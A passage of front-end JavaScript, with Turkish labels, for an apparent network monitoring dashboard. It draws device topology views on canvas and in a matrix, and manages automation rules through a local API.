  const bc = $("topoBreadcrumb");
  if (!bc) return;
  let html = `<button class="topo-crumb ${!topoState.focusedGroup ? "active" : ""}" onclick="setTopoFocusedGroup(null)">🌐 Tüm Ağ (${groups.reduce((a, [,arr]) => a + arr.length, 0)})</button>`;
  if (topoState.focusedGroup) {
    html += `<span style="color:var(--dim)">›</span>
      <span class="topo-crumb active">${escHtml(topoState.focusedGroup)} (${totalInGroup})</span>`;
  } else if (topoState.layout !== "matrix") {
    groups.forEach(([cat, arr]) => {
      html += `<button class="topo-crumb" onclick="setTopoFocusedGroup('${escHtml(cat)}')">${escHtml(cat)} <span class="c-cyan">${arr.length}</span></button>`;
    });
  }
  if (topoState.focusedGroup && totalPages > 1 && topoState.layout !== "matrix") {
    html += `<div class="topo-pager">
      <button ${topoState.page <= 0 ? "disabled" : ""} onclick="setTopoPage(${topoState.page - 1})">‹ Önceki</button>
      <span>Sayfa <b>${topoState.page + 1}</b> / ${totalPages}</span>
      <button ${topoState.page >= totalPages - 1 ? "disabled" : ""} onclick="setTopoPage(${topoState.page + 1})">Sonraki ›</button>
    </div>`;
  }
  bc.innerHTML = html;
}

function renderTopoMatrix(groups, q) {
  const box = $("topoMatrix");
  if (!box) return;
  const sig = [
    topoState.sim500, q, topoState.selectedIp,
    [...topoState.collapsedMatrixGroups].join(","),
    groups.map(([cat, arr]) => cat + ":" + arr.map(d => d.ip + d.control_mode + (d.active ? 1 : 0)).join("")).join("|")
  ].join("##");
  if (sig === topoState.lastMatrixSig) return;
  topoState.lastMatrixSig = sig;

  const ownIp = appData ? appData.own_ip : "";
  const matches = (d) => !q || [d.ip, d.mac, d.display_name, d.vendor, d.device_type].join(" ").toLowerCase().includes(q);

  if (!groups.length) {
    box.innerHTML = '<div class="empty-state"><div class="es-icon">🔎</div>Gösterilecek cihaz bulunamadı.</div>';
    return;
  }

  box.innerHTML = groups.map(([cat, arr]) => {
    const collapsed = topoState.collapsedMatrixGroups.has(cat);
    const activeCnt = arr.filter(d => d.active).length;
    const tiles = collapsed ? "" : `<div class="tm-grid">${arr.map(d => {
      const hit = matches(d);
      const stCls = d.control_mode === "block" ? "st-block"
        : d.control_mode === "watch" ? "st-watch"
        : d.control_mode === "throttle" ? "st-throttle"
        : d.ip === ownIp ? "st-own"
        : d.active ? "st-active" : "st-passive";
      const selCls = topoState.selectedIp === d.ip ? " selected" : "";
      const dimCls = (q && !hit) ? " dimmed" : "";
      const oct = "." + d.ip.split(".").pop();
      return `<div class="tm-tile ${stCls}${selCls}${dimCls}" data-ip="${escHtml(d.ip)}" title="${escHtml(d.display_name)} (${escHtml(d.ip)})">
        <div class="tm-oct">${escHtml(oct)}</div>
        <div class="tm-sub">${escHtml(d.display_name.slice(0, 9))}</div>
      </div>`;
    }).join("")}</div>`;

    return `<div class="tm-group">
      <div class="tm-group-head" data-cat="${escHtml(cat)}">
        <div class="tm-group-title">${collapsed ? "▸" : "▾"} ${escHtml(cat)}</div>
        <div class="tm-group-meta">${activeCnt} aktif / ${arr.length} cihaz</div>
      </div>
      ${tiles}
    </div>`;
  }).join("");

  box.querySelectorAll(".tm-group-head").forEach(el => {
    el.onclick = () => {
      const cat = el.dataset.cat;
      if (topoState.collapsedMatrixGroups.has(cat)) topoState.collapsedMatrixGroups.delete(cat);
      else topoState.collapsedMatrixGroups.add(cat);
      topoState.lastMatrixSig = "";
      renderTopoMatrix(groups, q);
    };
  });

  box.querySelectorAll(".tm-tile").forEach(el => {
    el.onclick = () => {
      topoState.selectedIp = el.dataset.ip;
      topoState.lastMatrixSig = "";
      renderTopoInspector(true);
      renderTopoMatrix(groups, q);
    };
  });
}

function getEdgeStyle(d, q, hit, dense = false) {
  const traffic = (d.down_kbps || 0) + (d.up_kbps || 0);
  const w = d.control_mode !== "normal" ? 2.0
    : traffic > 250 ? 1.8
    : dense ? 0.75 : 1.05;
  const alphaActive = dense ? 0.24 : 0.36;
  return {
    color: d.control_mode === "block" ? "#fb7185"
         : d.control_mode === "watch" ? "#818cf8"
         : d.control_mode === "throttle" ? "#fbbf24"
         : d.is_rogue_client ? "rgba(251,191,36,0.52)"
         : d.active ? `rgba(52,211,153,${alphaActive})` : "rgba(100,116,139,0.16)",
    width: w,
    dashed: d.control_mode === "block",
    dim: Boolean(q && !hit),
    traffic
  };
}

function makeQuadControl(x1, y1, x2, y2, bend) {
  const mx = (x1 + x2) / 2, my = (y1 + y2) / 2;
  const dx = x2 - x1, dy = y2 - y1;
  const len = Math.hypot(dx, dy) || 1;
  return {cx: mx - (dy / len) * bend, cy: my + (dx / len) * bend};
}

function computeTopoGraph() {
  const onlyActive = $("topoOnlyActive").checked;
  const q = ($("topoSearch").value || "").trim().toLowerCase();
  const source = getTopoDevicesSource();
  const gwIp = appData ? appData.gateway : "";
  const ownIp = appData ? appData.own_ip : "";
  const allNonGw = source.filter(d => d.ip !== gwIp);
  const brandFlt = $("topoBrandFilter") ? $("topoBrandFilter").value : "all";
  const visibleDevs = allNonGw.filter(d => (!onlyActive || d.active || d.control_mode !== "normal" || d.ip === ownIp) && matchesBrandFilter(d, brandFlt));

  $("topoStatsHint").textContent = `Haritada: ${visibleDevs.length} / ${allNonGw.length} cihaz`;

  const groupsMap = new Map();
  visibleDevs.forEach(d => {
    const cat = getTopoCategory(d);
    if (!groupsMap.has(cat)) groupsMap.set(cat, []);
    groupsMap.get(cat).push(d);
  });
  const fixedOrder = [
    "Yönetici (Bu PC)",
    "Mobil Cihazlar",
    "Bilgisayarlar",
    "Sanal Hotspot / AP",
    "Sahte Wi-Fi",
    "Ağ & AP",
    "Diğer / IoT"
  ];
  const groups = [...groupsMap.entries()].sort((a, b) => {
    const ia = fixedOrder.indexOf(a[0]);
    const ib = fixedOrder.indexOf(b[0]);
    if (ia !== -1 && ib !== -1) return ia - ib;
    if (ia !== -1) return -1;
    if (ib !== -1) return 1;
    return a[0].localeCompare(b[0]);
  });
  groups.forEach(([, arr]) => {
    arr.sort((x, y) => {
      const px = (x.ip || "").split(".").map(Number);
      const py = (y.ip || "").split(".").map(Number);
      for (let k = 0; k < 4; k++) {
        if ((px[k] || 0) !== (py[k] || 0)) return (px[k] || 0) - (py[k] || 0);
      }
      return String(x.ip || "").localeCompare(String(y.ip || ""));
    });
  });

  if (topoState.focusedGroup && !groupsMap.has(topoState.focusedGroup)) {
    topoState.focusedGroup = null;
  }

  if (topoState.layout === "matrix") {
    renderTopoBreadcrumb(groups, 1, visibleDevs.length);
    renderTopoMatrix(groups, q);
    return {isMatrix: true};
  }

  const matchesSearch = (d) => !q || [d.ip, d.mac, d.display_name, d.vendor, d.device_type].join(" ").toLowerCase().includes(q);
  const nodes = [];
  const edges = [];
  const dense = visibleDevs.length > 90;

  if (topoState.focusedGroup) {
    // DRILL-DOWN MODU: Seçili kategoriye odaklan (60'arlı sayfalar, geniş nefes alan nöron ağı)
    const arr = groupsMap.get(topoState.focusedGroup) || [];
    const totalPages = Math.max(1, Math.ceil(arr.length / TOPO_PAGE_SIZE));
    if (topoState.page >= totalPages) topoState.page = totalPages - 1;
    const pageSlice = arr.slice(topoState.page * TOPO_PAGE_SIZE, (topoState.page + 1) * TOPO_PAGE_SIZE);
    renderTopoBreadcrumb(groups, totalPages, arr.length);

    if (topoState.layout === "tree") {
      nodes.push({id: "gw", kind: "gateway", x: -340, y: 0, r: 28, label: "MODEM", sub: gwIp || "Gateway"});
      nodes.push({
        id: "grp:" + topoState.focusedGroup, kind: "group", groupKey: topoState.focusedGroup,
        x: -170, y: 0, r: 26, label: topoState.focusedGroup,
        count: arr.length, activeCount: arr.filter(d => d.active).length
      });
      edges.push({from: "gw", to: "grp:" + topoState.focusedGroup, x1: -340, y1: 0, x2: -170, y2: 0, color: "rgba(56,189,248,0.48)", width: 2.2, mode: "line", pulseColor: "#38bdf8"});

      const cols = Math.min(4, Math.max(1, Math.ceil(pageSlice.length / 12)));
      const rowsPerCol = Math.ceil(pageSlice.length / cols);
      pageSlice.forEach((d, idx) => {
        const col = Math.floor(idx / rowsPerCol);
        const row = idx % rowsPerCol;
        const nx = 30 + col * 135;
        const ny = (row - (rowsPerCol - 1) / 2) * 52;
        const hit = matchesSearch(d);
        nodes.push({id: d.ip, kind: "device", groupKey: topoState.focusedGroup, dev: d, x: nx, y: ny, r: d.ip === ownIp ? 16 : 12.5, match: hit});
        edges.push({from: "grp:" + topoState.focusedGroup, to: d.ip, groupKey: topoState.focusedGroup, x1: -170, y1: 0, x2: nx, y2: ny, ...getEdgeStyle(d, q, hit, false), mode: "cubic"});
      });
    } else {
      const hubId = "grp:" + topoState.focusedGroup;
      nodes.push({
        id: hubId, kind: "group", groupKey: topoState.focusedGroup,
        x: 0, y: 0, r: 28, label: topoState.focusedGroup,
        count: arr.length, activeCount: arr.filter(d => d.active).length
      });
      const golden = 2.399963229728653;
      pageSlice.forEach((d, i) => {
        const rad = 95 + Math.sqrt(i + 1) * 34;
        const ang = i * golden;
        const nx = Math.cos(ang) * rad;
        const ny = Math.sin(ang) * rad;
        const hit = matchesSearch(d);
        const bend = ((i % 2 === 0) ? 1 : -1) * Math.min(28, rad * 0.14);
        const {cx, cy} = makeQuadControl(0, 0, nx, ny, bend);
        nodes.push({id: d.ip, kind: "device", groupKey: topoState.focusedGroup, dev: d, x: nx, y: ny, r: d.ip === ownIp ? 17 : 12.5, match: hit});
        edges.push({from: hubId, to: d.ip, groupKey: topoState.focusedGroup, x1: 0, y1: 0, x2: nx, y2: ny, cx, cy, ...getEdgeStyle(d, q, hit, false), mode: "quad"});
      });
    }
  } else {
    // TÜM AĞ GÖRÜNÜMÜ
    renderTopoBreadcrumb(groups, 1, visibleDevs.length);

    if (topoState.layout === "tree") {
      nodes.push({id: "gw", kind: "gateway", x: -360, y: 0, r: 30, label: "MODEM", sub: gwIp || "Gateway"});
      const gGap = 104;
      const expandInline = visibleDevs.length <= 30;
      groups.forEach(([cat, arr], gIdx) => {
        const gy = (gIdx - (groups.length - 1) / 2) * gGap;
        const gx = -130;
        const hubId = "grp:" + cat;
        nodes.push({
          id: hubId, kind: "group", groupKey: cat, x: gx, y: gy, r: 24,
          label: cat, count: arr.length, activeCount: arr.filter(d => d.active).length
        });
        edges.push({from: "gw", to: hubId, groupKey: cat, x1: -360, y1: 0, x2: gx, y2: gy, color: "rgba(56,189,248,0.42)", width: 2, mode: "cubic", pulseColor: "#38bdf8"});

        if (expandInline) {
          arr.forEach((d, i) => {
            const nx = 90 + Math.floor(i / 6) * 125;
            const ny = gy + ((i % 6) - Math.min(arr.length, 6) / 2 + 0.5) * 44;
            const hit = matchesSearch(d);
            nodes.push({id: d.ip, kind: "device", groupKey: cat, dev: d, x: nx, y: ny, r: d.ip === ownIp ? 16 : 12.5, match: hit});
            edges.push({from: hubId, to: d.ip, groupKey: cat, x1: gx, y1: gy, x2: nx, y2: ny, ...getEdgeStyle(d, q, hit, false), mode: "cubic"});
          });
        }
      });
    } else {
      // 🧠 CANLI SİNİR AĞI (NEURAL NETWORK + SEMANTIC ZOOM)
      // Tüm cihazlar kategorilerinin etrafında organik nöron bulutu olarak görünür (50'de de 500'de de!)
      nodes.push({id: "gw", kind: "gateway", x: 0, y: 0, r: 30, label: "MODEM", sub: gwIp || "Gateway"});

      const gCount = Math.max(1, groups.length);
      const baseHubR = dense ? 235 : 155;
      const golden = 2.399963229728653;

      groups.forEach(([cat, arr], gIdx) => {
        const midAngle = (gIdx / gCount) * Math.PI * 2 - Math.PI / 2;
        const wedge = (Math.PI * 2) / gCount;
        // Büyük kümeleri merkeze göre biraz daha dışa yerleştirerek çakışmayı sıfırla
        const extraR = Math.min(110, Math.sqrt(arr.length) * (dense ? 7.5 : 4));
        const hubR = baseHubR + extraR * 0.45;
        const hx = Math.cos(midAngle) * hubR;
        const hy = Math.sin(midAngle) * hubR;
        const hubId = "grp:" + cat;
        const activeCnt = arr.filter(d => d.active).length;

        nodes.push({
          id: hubId, kind: "group", groupKey: cat, x: hx, y: hy,
          r: dense ? Math.min(26, 18 + Math.sqrt(arr.length) * 0.55) : 22,
          label: cat, count: arr.length, activeCount: activeCnt
        });

        const hubBend = ((gIdx % 2 === 0) ? 1 : -1) * 26;
        const hCtrl = makeQuadControl(0, 0, hx, hy, hubBend);
        edges.push({
          from: "gw", to: hubId, groupKey: cat,
          x1: 0, y1: 0, x2: hx, y2: hy, cx: hCtrl.cx, cy: hCtrl.cy,
          color: "rgba(56,189,248,0.45)", width: 2.2, mode: "quad", pulseColor: "#38bdf8"
        });

        // Kategori etrafında organik nöron bulutu (Altın açı + sektör yönelimli yayılım)
        const neuronR = dense ? (arr.length > 150 ? 5.8 : 7.2) : (arr.length > 25 ? 9.5 : 12.5);
        const spreadStep = dense ? (arr.length > 150 ? 14.5 : 18) : 25;
        const cloudNodes = [];

        arr.forEach((d, i) => {
          // Nöronları hub'ın dışa bakan yarımküresine ağırlıklı, hafif organik sarmalla diz
          const localR = (dense ? 38 : 44) + Math.sqrt(i + 1) * spreadStep;
          const rawAng = i * golden;
          // Sektör dışına taşmayı engellemek için açıyı hub'ın dış yönüne doğru hafifçe topla
          const maxFan = Math.min(Math.PI * 0.88, wedge * 0.62 + 0.55);
          const relAng = ((rawAng % (Math.PI * 2)) - Math.PI) * (maxFan / Math.PI);
          const ang = midAngle + relAng;

          const nx = hx + Math.cos(ang) * localR;
          const ny = hy + Math.sin(ang) * localR;
          const hit = matchesSearch(d);
          const r = d.ip === ownIp ? Math.max(13, neuronR + 4) : (d.control_mode !== "normal" ? Math.max(9.5, neuronR + 2) : neuronR);

          const nodeObj = {id: d.ip, kind: "device", groupKey: cat, dev: d, x: nx, y: ny, r, match: hit};
          nodes.push(nodeObj);
          cloudNodes.push(nodeObj);

          const bend = ((i % 2 === 0) ? 1 : -1) * Math.min(26, localR * 0.16);
          const {cx, cy} = makeQuadControl(hx, hy, nx, ny, bend);
          edges.push({
            from: hubId, to: d.ip, groupKey: cat,
            x1: hx, y1: hy, x2: nx, y2: ny, cx, cy,
            ...getEdgeStyle(d, q, hit, dense), mode: "quad"
          });
        });

        // Sinir ağı dokusu: aynı kümedeki yakın komşu nöronlar arasında çok ince sinaps bağları
        if (cloudNodes.length > 2 && cloudNodes.length <= 280) {
          const maxDist = dense ? 44 : 74;
          const maxDist2 = maxDist * maxDist;
          for (let i = 0; i < cloudNodes.length; i++) {
            let links = 0;
            const a = cloudNodes[i];
            for (let j = i + 1; j < Math.min(cloudNodes.length, i + 14); j++) {
              const b = cloudNodes[j];
              const dx = a.x - b.x, dy = a.y - b.y;
              if (dx * dx + dy * dy <= maxDist2) {
                edges.push({
                  from: a.id, to: b.id, groupKey: cat,
                  x1: a.x, y1: a.y, x2: b.x, y2: b.y,
                  color: "rgba(56,189,248,0.08)", width: 0.65,
                  mode: "line", filament: true, dim: Boolean(q && !a.match && !b.match)
                });
                if (++links >= 2) break;
              }
            }
          }
        }
      });
    }
  }

  topoState.nodes = nodes;
  topoState.edges = edges;

  // Canlı sinaps ışık sinyallerini (pulses) oluştur
  const pulses = [];
  const activeEdges = edges.filter(e => !e.filament && !e.dashed && !e.dim && (e.pulseColor || e.traffic > 0));
  const step = Math.max(1, Math.floor(activeEdges.length / 42));
  for (let i = 0; i < activeEdges.length; i += step) {
    const e = activeEdges[i];
    const speed = e.pulseColor ? 0.0055 : Math.min(0.014, 0.004 + (e.traffic || 10) * 0.000012);
    pulses.push({
      edge: e,
      t: (i * 0.37) % 1,
      speed,
      color: e.pulseColor || (e.color.startsWith("#") ? e.color : "#34d399")
    });
  }
  topoState.pulses = pulses;
  return {isMatrix: false};
}

function drawPillLabel(ctx, text, cx, cy, font, textColor, bgColor, borderColor, placedRects, forceDraw = false) {
  ctx.font = font;
  const tw = ctx.measureText(text).width;
  const padX = 6;
  const bw = tw + padX * 2;
  const bh = 16;
  const rx = cx - bw / 2;
  const ry = cy - bh / 2;
  const rect = {x1: rx - 2, y1: ry - 2, x2: rx + bw + 2, y2: ry + bh + 2};

  if (!forceDraw) {
    for (let i = 0; i < placedRects.length; i++) {
      const o = placedRects[i];
      if (!(rect.x2 < o.x1 || rect.x1 > o.x2 || rect.y2 < o.y1 || rect.y1 > o.y2)) {
        return false;
      }
    }
  }
  placedRects.push(rect);

  ctx.save();
  ctx.fillStyle = bgColor;
  ctx.strokeStyle = borderColor;
  ctx.lineWidth = 1;
  ctx.beginPath();
  ctx.roundRect(rx, ry, bw, bh, 5);
  ctx.fill();
  ctx.stroke();

  ctx.fillStyle = textColor;
  ctx.textAlign = "center";
  ctx.textBaseline = "middle";
  ctx.fillText(text, cx, cy + 0.5);
  ctx.restore();
  return true;
}

function evalEdgePoint(e, t) {
  if (e.mode === "quad") {
    const mt = 1 - t;
    return {
      x: mt * mt * e.x1 + 2 * mt * t * e.cx + t * t * e.x2,
      y: mt * mt * e.y1 + 2 * mt * t * e.cy + t * t * e.y2
    };
  }
  if (e.mode === "cubic") {
    const mx = (e.x1 + e.x2) / 2;
    const mt = 1 - t;
    return {
      x: mt*mt*mt*e.x1 + 3*mt*mt*t*mx + 3*mt*t*t*mx + t*t*t*e.x2,
      y: mt*mt*mt*e.y1 + 3*mt*mt*t*e.y1 + 3*mt*t*t*e.y2 + t*t*t*e.y2
    };
  }
  return {x: e.x1 + (e.x2 - e.x1) * t, y: e.y1 + (e.y2 - e.y1) * t};
}

function ensureTopoAnimation() {
  if (topoState.animId) return;
  const tick = () => {
    const tabActive = $("tab-topology").classList.contains("active");
    if (!tabActive || topoState.layout === "matrix" || !appData) {
      topoState.animId = null;
      return;
    }
    if (topoState.pulses.length && !topoState.dragging) {
      topoState.pulses.forEach(p => {
        p.t += p.speed;
        if (p.t >= 1) p.t -= 1;
      });
      renderTopologyFrame();
    }
    topoState.animId = requestAnimationFrame(tick);
  };
  topoState.animId = requestAnimationFrame(tick);
}

function renderTopologyFrame() {
  const c = $("topologyCanvas");
  if (!c || !c.clientWidth || !appData || topoState.layout === "matrix") return;

  const w = c.clientWidth, h = c.clientHeight, dpr = window.devicePixelRatio || 1;
  if (c.width !== Math.round(w * dpr) || c.height !== Math.round(h * dpr)) {
    c.width = Math.round(w * dpr);
    c.height = Math.round(h * dpr);
  }
  const ctx = c.getContext("2d");
  ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
  ctx.clearRect(0, 0, w, h);

  const toScreen = (wx, wy) => ({
    x: w / 2 + topoState.panX + wx * topoState.zoom,
    y: h / 2 + topoState.panY + wy * topoState.zoom
  });

  // Spotlight: üzerine gelinen düğümün/grubun dalını öne çıkar
  const hoveredNode = topoState.hoveredId ? topoState.nodes.find(n => n.id === topoState.hoveredId) : null;
  const spotGroup = hoveredNode && hoveredNode.kind === "group" ? hoveredNode.groupKey : null;
  const spotDevice = hoveredNode && hoveredNode.kind === "device" ? hoveredNode.id : null;
  const spotDevGroup = hoveredNode && hoveredNode.kind === "device" ? hoveredNode.groupKey : null;

  const q = ($("topoSearch").value || "").trim();
  const ownIp = appData.own_ip;
  const z = topoState.zoom;

  // 1. Dünya uzayında sinaps çizgileri, canlı sinyaller ve nöronlar
  ctx.save();
  ctx.translate(w / 2 + topoState.panX, h / 2 + topoState.panY);
  ctx.scale(z, z);

  topoState.edges.forEach(e => {
    let alpha = e.dim ? 0.08 : 1;
    let lw = e.width;
    if (spotDevice) {
      const onPath = e.to === spotDevice || e.from === spotDevice || (e.from === "gw" && e.groupKey === spotDevGroup);
      alpha = onPath ? 1 : 0.14;
      if (onPath && !e.filament) lw = Math.max(lw, 2.1);
    } else if (spotGroup) {
      const onGrp = e.groupKey === spotGroup;
      alpha = onGrp ? 1 : 0.14;
    }

    ctx.save();
    ctx.globalAlpha = alpha;
    ctx.beginPath();
    ctx.strokeStyle = e.color;
    ctx.lineWidth = lw;
    if (e.dashed) ctx.setLineDash([6, 5]);
    ctx.moveTo(e.x1, e.y1);
    if (e.mode === "quad") {
      ctx.quadraticCurveTo(e.cx, e.cy, e.x2, e.y2);
    } else if (e.mode === "cubic") {
      const mx = (e.x1 + e.x2) / 2;
      ctx.bezierCurveTo(mx, e.y1, mx, e.y2, e.x2, e.y2);
    } else {
      ctx.lineTo(e.x2, e.y2);
    }
    ctx.stroke();
    ctx.restore();
  });

  // Canlı sinaps ışık sinyalleri
  topoState.pulses.forEach(p => {
    if (spotGroup && p.edge.groupKey !== spotGroup) return;
    if (spotDevice && p.edge.to !== spotDevice && !(p.edge.from === "gw" && p.edge.groupKey === spotDevGroup)) return;
    const pt = evalEdgePoint(p.edge, p.t);
    ctx.save();
    ctx.beginPath();
    ctx.arc(pt.x, pt.y, p.edge.pulseColor ? 2.8 : 2.1, 0, Math.PI * 2);
    ctx.fillStyle = p.color;
    ctx.shadowColor = p.color;
    ctx.shadowBlur = 8;
    ctx.fill();
    ctx.restore();
  });

  // Düğümler (Nöronlar)
  topoState.nodes.forEach(n => {
    const isHover = topoState.hoveredId === n.id;
    const isSelected = (n.kind === "device" && topoState.selectedIp === n.dev.ip)
      || (n.kind === "gateway" && (topoState.selectedIp === appData.gateway || topoState.selectedIp === "__gateway__"));

    let alpha = (n.kind === "device" && q && !n.match) ? 0.14 : 1;
    if (spotDevice) {
      const keep = n.id === spotDevice || n.kind === "gateway" || (n.kind === "group" && n.groupKey === spotDevGroup);
      if (!keep) alpha = 0.2;
    } else if (spotGroup) {
      const keep = n.kind === "gateway" || n.groupKey === spotGroup;
      if (!keep) alpha = 0.2;
    }

    ctx.save();
    ctx.globalAlpha = alpha;

    if (n.kind === "gateway") {
      ctx.beginPath();
      ctx.arc(n.x, n.y, n.r + 8, 0, Math.PI * 2);
      ctx.fillStyle = "rgba(56,189,248,0.08)";
      ctx.fill();

      ctx.beginPath();
      ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
      ctx.fillStyle = "#0b1528";
      ctx.fill();
      ctx.lineWidth = isSelected || isHover ? 3.5 : 2.8;
      ctx.strokeStyle = "#38bdf8";
      ctx.shadowColor = "rgba(56,189,248,0.5)";
      ctx.shadowBlur = 14;
      ctx.stroke();
      ctx.shadowBlur = 0;

      ctx.font = "bold 11px Inter, sans-serif";
      ctx.fillStyle = "#38bdf8";
      ctx.textAlign = "center";
      ctx.textBaseline = "middle";
      ctx.fillText("MODEM", n.x, n.y);
    } else if (n.kind === "group") {
      if (isHover) {
        ctx.beginPath();
        ctx.arc(n.x, n.y, n.r + 6, 0, Math.PI * 2);
        ctx.strokeStyle = "rgba(56,189,248,0.55)";
        ctx.lineWidth = 2;
        ctx.stroke();
      }
      ctx.beginPath();
      ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
      ctx.fillStyle = "#0f1c33";
      ctx.fill();
      ctx.lineWidth = 2;
      ctx.strokeStyle = "#38bdf8";
      ctx.stroke();

      const ratio = n.count > 0 ? (n.activeCount / n.count) : 0;
      if (ratio > 0) {
        ctx.beginPath();
        ctx.arc(n.x, n.y, n.r + 2.5, -Math.PI / 2, -Math.PI / 2 + Math.PI * 2 * ratio);
        ctx.strokeStyle = "#34d399";
        ctx.lineWidth = 2.4;
        ctx.stroke();
      }

      ctx.font = "bold 11.5px Inter, sans-serif";
      ctx.fillStyle = "#f8fafc";
      ctx.textAlign = "center";
      ctx.textBaseline = "middle";
      ctx.fillText(String(n.count), n.x, n.y);
    } else {
      const d = n.dev;
      const stroke = d.control_mode === "block" ? "#fb7185"
        : d.control_mode === "watch" ? "#818cf8"
        : d.control_mode === "throttle" ? "#fbbf24"
        : d.is_rogue_client ? "#fbbf24"
        : d.ip === ownIp ? "#38bdf8"
        : d.active ? "#34d399" : "#475569";

      const fill = d.control_mode === "block" ? "#3f1824"
        : d.control_mode === "watch" ? "#252958"
        : d.control_mode === "throttle" ? "#3b2c10"
        : d.is_rogue_client ? "#3b2c10"
        : d.ip === ownIp ? "#0c3b5e"
        : d.active ? "#102a27" : "#131c2e";

      if (isSelected || isHover) {
        ctx.beginPath();
        ctx.arc(n.x, n.y, n.r + 5, 0, Math.PI * 2);
        ctx.strokeStyle = "rgba(56,189,248,0.65)";
        ctx.lineWidth = 2;
        ctx.stroke();
      }

      ctx.beginPath();
      ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
      ctx.fillStyle = fill;
      ctx.fill();
      ctx.lineWidth = isSelected ? 2.6 : 1.7;
      ctx.strokeStyle = stroke;
      if (d.active && (d.down_kbps > 50 || d.control_mode !== "normal" || d.ip === ownIp)) {
        ctx.shadowColor = stroke;
        ctx.shadowBlur = 9;
      }
      ctx.stroke();
      ctx.shadowBlur = 0;

      if (d.open_vuln_count > 0) {
        ctx.beginPath();
        ctx.arc(n.x, n.y, n.r + 3.5, 0, Math.PI * 2);
        ctx.strokeStyle = d.has_critical_vuln ? "#fb7185" : "#fbbf24";
        ctx.lineWidth = 1.8;
        ctx.setLineDash([3, 3]);
        ctx.stroke();
        ctx.setLineDash([]);
      }

      // Semantik Zoom: ekranda düğüm yeterince büyükse son okteti (.184) içine yaz
      const rScreen = n.r * z;
      if (rScreen >= 9.5 || isHover || isSelected) {
        ctx.font = `bold ${Math.max(7.5, Math.min(9.5, n.r * 0.72))}px JetBrains Mono, monospace`;
        ctx.fillStyle = "#f1f5f9";
        ctx.textAlign = "center";
        ctx.textBaseline = "middle";
        ctx.fillText("." + d.ip.split(".").pop(), n.x, n.y);
      }
    }
    ctx.restore();
  });
  ctx.restore();

  // 2. EKRAN UZAYINDA ÇAKIŞMASIZ ETİKETLER (Semantic Zoom + Bounding Box Collision)
  const placedRects = [];
  const forceLabels = $("topoShowLabels").checked;
  const labelTasks = [];

  topoState.nodes.forEach(n => {
    const sc = toScreen(n.x, n.y);
    const rPx = n.r * z;
    if (sc.x < -80 || sc.x > w + 80 || sc.y < -40 || sc.y > h + 40) return;

    if (n.kind === "gateway") {
      labelTasks.push({
        prio: 100, text: n.sub, x: sc.x, y: sc.y + rPx + 13,
        font: "600 10.5px JetBrains Mono, monospace",
        color: "#94a3b8", bg: "rgba(6,10,19,0.92)", border: "rgba(56,189,248,0.35)", force: true
      });
    } else if (n.kind === "group") {
      labelTasks.push({
        prio: 92, text: n.label, x: sc.x, y: sc.y + rPx + 14,
        font: "600 11px Inter, sans-serif",
        color: "#f1f5f9", bg: "rgba(9,14,26,0.92)", border: "rgba(56,189,248,0.5)", force: false
      });
    } else {
      const d = n.dev;
      const isHover = topoState.hoveredId === n.id;
      const isSelected = topoState.selectedIp === d.ip;
      const isMatch = q && n.match;
      const isSpecial = d.ip === ownIp || d.control_mode !== "normal";
      const wantLabel = isHover || isSelected || isMatch || isSpecial || (forceLabels && z >= 0.65) || z >= 1.25 || topoState.nodes.length <= 22;
      if (!wantLabel) return;

      const prio = isSelected ? 98 : isHover ? 97 : isMatch ? 86 : isSpecial ? 72 : 40;
      labelTasks.push({
        prio, text: d.display_name.slice(0, 16), x: sc.x, y: sc.y + rPx + 11,
        font: "600 10px Inter, sans-serif",
        color: isSelected || isHover ? "#38bdf8" : "#e2e8f0",
        bg: "rgba(6,10,19,0.88)",
        border: isSelected || isHover ? "rgba(56,189,248,0.65)" : "rgba(45,62,94,0.65)",
        force: isHover || isSelected
      });
    }
  });

  labelTasks.sort((a, b) => b.prio - a.prio);
  labelTasks.forEach(t => {
    drawPillLabel(ctx, t.text, t.x, t.y, t.font, t.color, t.bg, t.border, placedRects, t.force);
  });
}

function drawTopology() {
  bindTopoEvents();
  if (!appData) return;
  if (topoState.frozen && topoState.nodes.length > 0 && topoState.layout !== "matrix") {
    renderTopologyFrame();
    if (topoState.selectedIp) renderTopoInspector(false);
    return;
  }

  const res = computeTopoGraph();
  if (res && res.isMatrix) {
    if (topoState.selectedIp) renderTopoInspector(false);
    return;
  }

  if (!topoState.autoFitted) {
    topoState.autoFitted = true;
    resetTopoView();
  } else {
    renderTopologyFrame();
  }

  if (topoState.selectedIp) renderTopoInspector(false);
  ensureTopoAnimation();
}


async function addAutoRule() {
  const target = ($("autoTargetInput").value || "*").trim();
  const trigger = $("autoTriggerSelect").value;
  const action_type = $("autoActionSelect").value;
  const action_target = ($("autoActionTargetInput").value || "").trim();
  try {
    const r = await fetch("/api/automation", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action: "add", target, trigger, action_type, action_target})
    });
    const res = await r.json();
    showToast(res.msg || "Kural eklendi", res.ok ? "ok" : "err");
    $("autoTargetInput").value = "";
    $("autoActionTargetInput").value = "";
    update();
  } catch (e) {}
}

async function toggleAutoRule(id) {
  try {
    await fetch("/api/automation", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action: "toggle", id})
    });
    update();
  } catch (e) {}
}

async function deleteAutoRule(id) {
  try {
    await fetch("/api/automation", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action: "delete", id})
    });
    update();
  } catch (e) {}
}

function renderOutageAndAutomation() {
  if (!appData) return;
  const osum = appData.outage_summary || {};
  const stab = osum.stability_pct != null ? osum.stability_pct : 100;
  const badge = $("outageStabilityBadge");
  if (badge) {
    badge.textContent = `%${stab} Kararlı`;
    badge.className = "tag " + (stab >= 98 ? "tag-on" : stab >= 90 ? "tag-rogue" : "tag-blk");
  }
  const hint = $("outageSummaryHint");
  if (hint) {
    const wh = osum.worst_hour;
    hint.textContent = wh
      ? `Toplam ${osum.total_samples || 0} ölçüm · En yoğun kayıp/düşüş saati: ${wh.hour} (%${wh.loss_pct} kayıp, ort ${wh.avg_down_mbps} Mbps)`
      : `Toplam ${osum.total_samples || 0} ölçüm kaydedildi`;
  }
  const hBox = $("hourlyOutageBox");
  if (hBox) {
    const rows = osum.hourly || [];
    hBox.innerHTML = rows.length
      ? rows.slice(-6).map(h => {
          const okPct = Math.max(0, Math.min(100, Math.round(100 - (h.loss_pct || 0))));
